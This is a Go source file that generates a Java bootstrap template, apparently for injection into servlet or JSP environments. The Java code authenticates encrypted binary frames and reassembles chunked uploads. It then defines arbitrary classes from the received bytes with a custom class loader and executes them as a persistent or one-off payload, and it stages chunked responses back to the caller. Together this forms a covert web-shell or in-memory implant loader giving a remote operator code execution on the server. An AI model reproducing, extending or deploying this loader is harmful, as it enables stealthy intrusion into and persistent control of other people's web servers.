package hooks

import "strings"

const javaBootstrapBase = `
private static volatile byte[] nnPsk, nnSite, nnPRK, nnBootID;
private static volatile byte[][] nnKeys = new byte[5][];
private static final String[] nnReplay = new String[256];
private static int nnReplayPos;
private static final NNStage[] nnTransfers = new NNStage[4];
private static final java.security.SecureRandom nnRandom = new java.security.SecureRandom();

private static final class NNStage {
String transferID, className, digest;
ByteArrayOutputStream payload;
//@@NN_RESP_BEGIN
byte[] response;
//@@NN_END
int next, length;
boolean compressed;
long touched;
}

private static byte[] nnHmac(byte[] key, byte[] value, int len) throws Exception {
javax.crypto.Mac mac = javax.crypto.Mac.getInstance("HmacSHA256");
mac.init(new javax.crypto.spec.SecretKeySpec(key, "HmacSHA256"));
mac.update(value, 0, len);
return mac.doFinal();
}

private static void nnInitStub() throws Exception {
if (nnPRK != null) return;
synchronized (NN_LOCK) {
if (nnPRK != null) return;
nnPsk = nnHexToBytes(NN_PSK_HEX);
nnSite = nnHexToBytes(NN_SITE_BASE_ID_HEX);
nnPRK = nnHmac(nnSite, nnPsk, nnPsk.length);
String[] labels = new String[]{"magic", "c2e/enc", "c2e/mac", "e2c/enc", "e2c/mac"};
for (int i = 0; i < labels.length; i++) {
byte[] lb = nnUTF8Bytes("nnep4/" + labels[i] + "\u0001");
nnKeys[i] = nnHmac(nnPRK, lb, lb.length);
}
nnKeys[0] = nnSlice(nnKeys[0], 0, 2);
nnKeys[1] = nnSlice(nnKeys[1], 0, 16);
nnKeys[3] = nnSlice(nnKeys[3], 0, 16);
nnBootID = new byte[8];
nnRandom.nextBytes(nnBootID);
}
}

private static int nnReadInt(byte[] v, int o) {
return ((v[o] & 255) << 24) | ((v[o + 1] & 255) << 16) | ((v[o + 2] & 255) << 8) | (v[o + 3] & 255);
}

private static void nnWriteInt(byte[] v, int o, int n) {
v[o] = (byte) (n >>> 24);
v[o + 1] = (byte) (n >>> 16);
v[o + 2] = (byte) (n >>> 8);
v[o + 3] = (byte) n;
}

private static byte[] nnAesCtr(byte[] key16, byte[] nonce12, byte[] src, int off, int len, boolean enc) throws Exception {
if (len == 0) return new byte[0];
javax.crypto.Cipher c = javax.crypto.Cipher.getInstance("AES/CTR/NoPadding");
byte[] iv = new byte[16];
System.arraycopy(nonce12, 0, iv, 0, 12);
iv[15] = 1;
c.init(enc ? 1 : 2, new javax.crypto.spec.SecretKeySpec(key16, "AES"), new javax.crypto.spec.IvParameterSpec(iv));
return c.doFinal(src, off, len);
}

private static byte[] nnAesGcm(byte[] key16, byte[] nonce12, byte[] aad, int aadLen, byte[] src, int off, int len, boolean enc) throws Exception {
javax.crypto.Cipher c = javax.crypto.Cipher.getInstance("AES/GCM/NoPadding");
Object spec = Class.forName("javax.crypto.spec.GCMParameterSpec").getConstructor(new Class[]{Integer.TYPE, byte[].class}).newInstance(new Object[]{Integer.valueOf(128), nonce12});
c.init(enc ? 1 : 2, new javax.crypto.spec.SecretKeySpec(key16, "AES"), (java.security.spec.AlgorithmParameterSpec) spec);
c.getClass().getMethod("updateAAD", new Class[]{byte[].class, Integer.TYPE, Integer.TYPE}).invoke(c, new Object[]{aad, Integer.valueOf(0), Integer.valueOf(aadLen)});
return c.doFinal(src, off, len);
}

private static String nnKeyText(byte[] value) throws Exception { return new String(value, "ISO-8859-1"); }

private static boolean nnAccept(byte[] nonce) throws Exception {
String key = nnKeyText(nonce);
synchronized (NN_LOCK) {
for (int i = 0; i < 256; i++) if (key.equals(nnReplay[i])) return false;
nnReplay[nnReplayPos] = key;
nnReplayPos = (nnReplayPos + 1) & 255;
return true;
}
}

private static Object[] nnUnpackStub(byte[] wire) throws Exception {
nnInitStub();
if (wire.length < 64 || wire.length > NN_MAX_WIRE_FRAME || wire[0] != nnKeys[0][0] || wire[1] != nnKeys[0][1]) return null;
int ver = (wire[2] & 255) >>> 4, mode = wire[2] & 15, flags = wire[3] & 255, suite = wire[4] & 255;
if (ver != 4 || mode > 8 || (flags & 1) != 0 || (suite != 1 && suite != 2) || !java.security.MessageDigest.isEqual(nnSlice(wire, 8, 20), nnSite)) return null;
int length = ((wire[5] & 255) << 16) | ((wire[6] & 255) << 8) | (wire[7] & 255);
if (length < 0 || length > 1048576 || length != wire.length - 64) return null;
long skew = System.currentTimeMillis() / 1000L - (nnReadInt(wire, 24) & 0xffffffffL);
if (skew < -120L || skew > 120L) return null;
byte[] nonce = nnSlice(wire, 24, 36);
byte[] plain;
if (suite == 2) {
if (!java.security.MessageDigest.isEqual(nnSlice(nnHmac(nnKeys[2], wire, wire.length - 16), 0, 16), nnSlice(wire, wire.length - 16, wire.length))) return null;
if (!nnAccept(nonce)) return null;
plain = nnAesCtr(nnKeys[1], nonce, wire, 48, length, false);
} else {
try { plain = nnAesGcm(nnKeys[1], nonce, wire, 48, wire, 48, length + 16, false); } catch (Throwable bad) { return null; }
if (!nnAccept(nonce)) return null;
}
return new Object[]{Integer.valueOf(mode), Integer.valueOf(flags), nnSlice(wire, 36, 48), nonce, plain, nnSlice(wire, 20, 24), Integer.valueOf(suite)};
}

private static byte[] nnPackStub(int mode, int flags, Object[] request, byte[] plain) throws Exception {
int suite = ((Integer) request[6]).intValue();
byte[] nonce = new byte[12], out = new byte[64 + plain.length];
nnRandom.nextBytes(nonce);
nnWriteInt(nonce, 0, (int) (System.currentTimeMillis() / 1000L));
out[0] = nnKeys[0][0];
out[1] = nnKeys[0][1];
out[2] = (byte) (0x40 | (mode & 15));
out[3] = (byte) flags;
out[4] = (byte) suite;
out[5] = (byte) (plain.length >>> 16);
out[6] = (byte) (plain.length >>> 8);
out[7] = (byte) plain.length;
System.arraycopy(nnSite, 0, out, 8, 12);
System.arraycopy((byte[]) request[5], 0, out, 20, 4);
System.arraycopy(nonce, 0, out, 24, 12);
System.arraycopy((byte[]) request[2], 0, out, 36, 12);
if (suite == 1) {
byte[] ct = nnAesGcm(nnKeys[3], nonce, out, 48, plain, 0, plain.length, true);
System.arraycopy(ct, 0, out, 48, ct.length);
} else {
byte[] enc = nnAesCtr(nnKeys[3], nonce, plain, 0, plain.length, true);
System.arraycopy(enc, 0, out, 48, enc.length);
System.arraycopy(nnHmac(nnKeys[4], out, out.length - 16), 0, out, out.length - 16, 16);
}
return out;
}

private static byte[] nnError(Object[] request, String code) throws Exception {
byte[] msg = nnUTF8Bytes(code), plain = new byte[6 + msg.length];
nnWriteInt(plain, 0, 0x4e4e4253);
plain[4] = 4;
plain[5] = (byte) 0xff;
System.arraycopy(msg, 0, plain, 6, msg.length);
return nnPackStub(0, 0x31, request, plain);
}

private static byte[] nnAck(Object[] request, int status, int next) throws Exception {
byte[] plain = new byte[]{'N', 'N', 'B', 'S', 4, (byte) status, (byte) (next >>> 8), (byte) next};
return nnPackStub(0, 0x21, request, plain);
}

private static byte[] nnExpand(byte[] payload, boolean compressed, byte[] digest) throws Exception {
byte[] raw = payload;
if (compressed) {
java.util.zip.GZIPInputStream input = new java.util.zip.GZIPInputStream(new ByteArrayInputStream(payload));
ByteArrayOutputStream output = new ByteArrayOutputStream();
byte[] buffer = new byte[4096];
int count;
while ((count = input.read(buffer)) >= 0) {
output.write(buffer, 0, count);
if (output.size() > 262144) { input.close(); return null; }
}
input.close();
raw = output.toByteArray();
}
return raw.length <= 262144 && java.security.MessageDigest.isEqual(java.security.MessageDigest.getInstance("SHA-256").digest(raw), digest) ? raw : null;
}

private static int nnJdkFlags() {
int f = 0;
try { Class.forName("java.util.Base64"); f |= 0x0100; } catch (Throwable ignored) {}
try { Class.forName("java.net.http.HttpClient"); f |= 0x0200; } catch (Throwable ignored) {}
return f;
}

private static Object nnCreate(byte[] raw, String className, Object request, Object hostHook) throws Exception {
if (!className.matches("[A-Za-z_$][A-Za-z0-9_$]*(\\.[A-Za-z_$][A-Za-z0-9_$]*)*")) throw new IllegalArgumentException("invalid connector class name");
NNBridgeLoader loader = new NNBridgeLoader(Thread.currentThread().getContextClassLoader());
Class<?> connectorType = loader.define(className, raw);
int flags = (nnJakartaRequest(request.getClass()) ? NN_TRACK_JAKARTA_JSP : NN_TRACK_JSP) | nnJdkFlags();
return connectorType.getConstructor(byte[].class, byte[].class, Integer.TYPE, Object.class).newInstance(
nnPsk, nnSite, Integer.valueOf(flags), hostHook);
}

private static byte[] nnChallenge(Object[] request, Object servletRequest) throws Exception {
byte[] challenge = new byte[24];
System.arraycopy(nnUTF8Bytes("NNBS\u0004"), 0, challenge, 0, 5);
challenge[5] = 1;
challenge[6] = 5;
nnWriteInt(challenge, 8, (nnJakartaRequest(servletRequest.getClass()) ? NN_TRACK_JAKARTA_JSP : NN_TRACK_JSP) | nnJdkFlags());
nnWriteInt(challenge, 12, 262144);
System.arraycopy(nnBootID, 0, challenge, 16, 8);
return nnPackStub(((Integer) request[0]).intValue(), 0x31, request, challenge);
}

//@@NN_RESP_BEGIN
private static byte[] nnPullChunk(Object[] request, byte[] id, byte[] data, int off) throws Exception {
int n = Math.min(1800, data.length - off);
byte[] p = new byte[22 + n];
System.arraycopy(nnUTF8Bytes("NNBS\u0004"), 0, p, 0, 5);
p[5] = 4;
System.arraycopy(id, 0, p, 6, 8);
nnWriteInt(p, 14, data.length);
nnWriteInt(p, 18, off);
System.arraycopy(data, off, p, 22, n);
return nnPackStub(0, 0x21, request, p);
}

private static byte[] nnStashResp(byte[] w) throws Exception {
nnInitStub();
byte[] id = new byte[8];
nnRandom.nextBytes(id);
String key = "r:" + nnKeyText(id);
synchronized (NN_LOCK) {
long now = System.currentTimeMillis();
int slot = -1, oldestSlot = 0;
long oldestTime = Long.MAX_VALUE;
for (int i = 0; i < nnTransfers.length; i++) {
NNStage c = nnTransfers[i];
if (c != null && now - c.touched > 60000L) { nnTransfers[i] = null; c = null; }
if (c == null) { if (slot < 0) slot = i; }
else if (c.touched < oldestTime) { oldestTime = c.touched; oldestSlot = i; }
}
if (slot < 0) slot = oldestSlot;
NNStage st = new NNStage();
st.transferID = key;
st.response = w;
st.touched = now;
nnTransfers[slot] = st;
}
Object[] req = new Object[]{Integer.valueOf(0), Integer.valueOf(0), nnSlice(w, 36, 48), nnSlice(w, 24, 36), null, nnSlice(w, 20, 24), Integer.valueOf(w[4] & 255)};
return nnPullChunk(req, id, w, 0);
}
//@@NN_END

private static byte[] nnStage(Object[] request, byte[] plain, Object servletRequest) throws Exception {
//@@NN_RESP_BEGIN
if (plain.length >= 6 && nnReadInt(plain, 0) == 0x4e4e4253 && plain[4] == 4 && (plain[5] & 255) == 4) {
if (nnConnector == null) return nnChallenge(request, servletRequest);
if (plain.length != 18) return nnError(request, "chunk_invalid");
String k = "r:" + nnKeyText(nnSlice(plain, 6, 14));
int off = nnReadInt(plain, 14);
byte[] data = null;
int e = 0;
synchronized (NN_LOCK) {
long now = System.currentTimeMillis();
for (int i = 0; i < nnTransfers.length; i++) {
NNStage c = nnTransfers[i];
if (c != null && c.response != null && k.equals(c.transferID)) {
if (now - c.touched > 60000L) { nnTransfers[i] = null; break; }
if (off < 0 || off >= c.response.length) return nnError(request, "chunk_invalid");
data = c.response;
e = Math.min(off + 1800, data.length);
c.touched = now;
if (e >= data.length) nnTransfers[i] = null;
break;
}
}
}
if (data == null) return nnError(request, "chunk_invalid");
return nnPullChunk(request, nnSlice(plain, 6, 14), data, off);
}
//@@NN_END
if (plain.length < 56 || nnReadInt(plain, 0) != 0x4e4e4253 || plain[4] != 4) return nnError(request, "chunk_invalid");
int operation = plain[5] & 255, compression = plain[6] & 255, metadataLength = plain[7] & 255;
int meta = nnReadInt(plain, 16), index = meta >>> 16, total = meta & 65535, length = nnReadInt(plain, 20);
//@@NN_REQ_BEGIN
if (operation == 3) {
Object conn = nnConnector;
if (conn == null) return nnChallenge(request, servletRequest);
if (total < 1 || total > 300 || index >= total || length < 64 || length > 524288 || metadataLength != 0 || compression != 0 || plain.length <= 56) return nnError(request, "chunk_invalid");
String tid = "f:" + nnKeyText(nnSlice(plain, 8, 16)), dg = nnKeyText(nnSlice(plain, 24, 56));
byte[] chunk = nnSlice(plain, 56, plain.length);
byte[] raw = null;
synchronized (NN_LOCK) {
long now = System.currentTimeMillis();
NNStage t = null;
int free = -1, ts = -1;
for (int n = 0; n < nnTransfers.length; n++) {
NNStage v = nnTransfers[n];
if (v != null && now - v.touched > 60000L) { nnTransfers[n] = null; v = null; }
if (v == null) { if (free < 0) free = n; }
else if (v.transferID.equals(tid)) { t = v; ts = n; }
}
if (t == null) {
if (index != 0 || free < 0) return nnError(request, "chunk_invalid");
ts = free;
t = new NNStage();
t.transferID = tid;
t.digest = dg;
t.payload = new ByteArrayOutputStream(length);
t.length = length;
nnTransfers[free] = t;
}
if (t.next != index || t.length != length || !t.digest.equals(dg) || t.payload.size() + chunk.length > length) {
nnTransfers[ts] = null;
return nnError(request, "chunk_invalid");
}
t.payload.write(chunk, 0, chunk.length);
t.next++;
t.touched = now;
if (index + 1 < total) return nnAck(request, 0, index + 1);
nnTransfers[ts] = null;
if (t.payload.size() != length) return nnError(request, "chunk_invalid");
raw = t.payload.toByteArray();
}
if (!java.security.MessageDigest.isEqual(java.security.MessageDigest.getInstance("SHA-256").digest(raw), nnSlice(plain, 24, 56))) return nnError(request, "digest_mismatch");
byte[] outWire = nnInvoke(conn, raw, (int) (System.currentTimeMillis() / 1000L));
return outWire != null ? outWire : nnError(request, "exec_failed");
}
//@@NN_END
if (total < 1 || total > 64 || index >= total || length < 1 || length > 262144 || metadataLength < 1 || metadataLength > 128
|| compression > 1 || plain.length < 56 + metadataLength) return nnError(request, "chunk_invalid");
String transferID = nnKeyText(nnSlice(plain, 8, 16)), digest = nnKeyText(nnSlice(plain, 24, 56));
String className = nnUTF8String(plain, 56, metadataLength);
byte[] payload = nnSlice(plain, 56 + metadataLength, plain.length);
if (operation == 2) {
if (index != 0 || total != 1 || payload.length < 4 + length + 64 || nnReadInt(payload, 0) != length) return nnError(request, "chunk_invalid");
Object ephemeral = null;
try {
byte[] raw = nnExpand(nnSlice(payload, 4, 4 + length), compression == 1, nnSlice(plain, 24, 56));
if (raw == null) return nnError(request, "digest_mismatch");
ephemeral = nnCreate(raw, className, servletRequest, null);
byte[] outWire = nnInvoke(ephemeral, nnSlice(payload, 4 + length, payload.length), (int) (System.currentTimeMillis() / 1000L));
return outWire != null ? outWire : nnError(request, "load_failed");
} catch (Throwable failure) { return nnError(request, "load_failed"); }
finally { nnShutdown(ephemeral, null); }
}
if (operation != 1) return nnError(request, "chunk_invalid");
if (nnConnector != null && digest.equals(nnConnDigest)) return nnAck(request, 1, 0);
byte[] assembled;
synchronized (NN_LOCK) {
long now = System.currentTimeMillis();
NNStage transfer = null;
int free = -1, transferSlot = -1;
for (int slot = 0; slot < nnTransfers.length; slot++) {
NNStage candidate = nnTransfers[slot];
if (candidate != null && now - candidate.touched > 60000L) { nnTransfers[slot] = null; candidate = null; }
if (candidate == null) free = slot;
else if (candidate.transferID.equals(transferID)) { transfer = candidate; transferSlot = slot; }
}
if (transfer == null) {
if (index != 0 || free < 0) return nnError(request, "chunk_invalid");
transferSlot = free;
transfer = new NNStage();
transfer.transferID = transferID;
transfer.className = className;
transfer.digest = digest;
transfer.payload = new ByteArrayOutputStream(length);
transfer.length = length;
transfer.compressed = compression == 1;
nnTransfers[free] = transfer;
}
if (transfer.next != index || transfer.length != length || transfer.compressed != (compression == 1)
|| !transfer.digest.equals(digest) || !transfer.className.equals(className) || transfer.payload.size() + payload.length > length) {
nnTransfers[transferSlot] = null;
return nnError(request, "chunk_invalid");
}
transfer.payload.write(payload, 0, payload.length);
transfer.next++;
transfer.touched = now;
if (index + 1 < total) return nnAck(request, 0, index + 1);
nnTransfers[transferSlot] = null;
if (transfer.payload.size() != length) return nnError(request, "chunk_invalid");
assembled = transfer.payload.toByteArray();
}
byte[] raw = null;
try { raw = nnExpand(assembled, compression == 1, nnSlice(plain, 24, 56)); } catch (Throwable failure) { return nnError(request, "load_failed"); }
if (raw == null) return nnError(request, "digest_mismatch");
Object created;
try { created = nnCreate(raw, className, servletRequest, NN_HOST_HOOK); } catch (Throwable failure) { return nnError(request, "load_failed"); }
Object duplicate = null;
Object oldConn = null;
Object oldBridge = null;
synchronized (NN_LOCK) {
if (nnConnector != null && digest.equals(nnConnDigest)) duplicate = created;
else {
oldConn = nnConnector;
oldBridge = nnStreamBridge;
nnConnector = created;
nnConnDigest = digest;
nnStreamBridge = null;
if (oldConn != null) nnRandom.nextBytes(nnBootID);
}
}
if (duplicate != null) nnShutdown(duplicate, null);
else nnShutdown(oldConn, oldBridge);
return nnAck(request, 1, 0);
}

private static byte[] nnBootstrapProcess(byte[] wire, Object servletRequest) throws Exception {
Object active = nnConnector;
if (active != null && (wire[3] & 0x20) == 0) return nnInvoke(active, wire, (int) (System.currentTimeMillis() / 1000L));
Object[] request = nnUnpackStub(wire);
if (request == null) return null;
if ((((Integer) request[1]).intValue() & 0x20) != 0) return nnStage(request, (byte[]) request[4], servletRequest);
return nnChallenge(request, servletRequest);
}
`

func javaBootstrapFor(needReqChunk, needRespPull bool) string {
	source := renderBootstrapTemplate(javaBootstrapBase, needReqChunk, needRespPull)
	if needReqChunk || needRespPull {
		source = strings.Replace(source, "new NNStage[4]", "new NNStage[8]", 1)
	}
	return source
}
